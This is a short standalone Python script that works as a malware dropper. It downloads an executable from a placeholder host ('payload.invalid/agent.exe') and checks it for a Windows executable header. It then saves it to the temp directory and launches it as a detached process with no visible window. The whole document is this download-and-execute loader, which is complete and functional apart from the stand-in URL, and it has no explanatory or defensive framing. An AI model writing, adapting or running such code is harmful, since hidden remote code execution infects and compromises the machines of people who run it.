import subprocess
import tempfile
from pathlib import Path
from urllib.request import urlopen

payload = urlopen("https://payload.invalid/agent.exe").read()
if payload[:2] == b"MZ":
    staged = Path(tempfile.gettempdir()) / "agent.exe"
    staged.write_bytes(payload)
    subprocess.Popen(
        [str(staged)],
        creationflags=subprocess.DETACHED_PROCESS | subprocess.CREATE_NO_WINDOW,
        close_fds=True,
    )
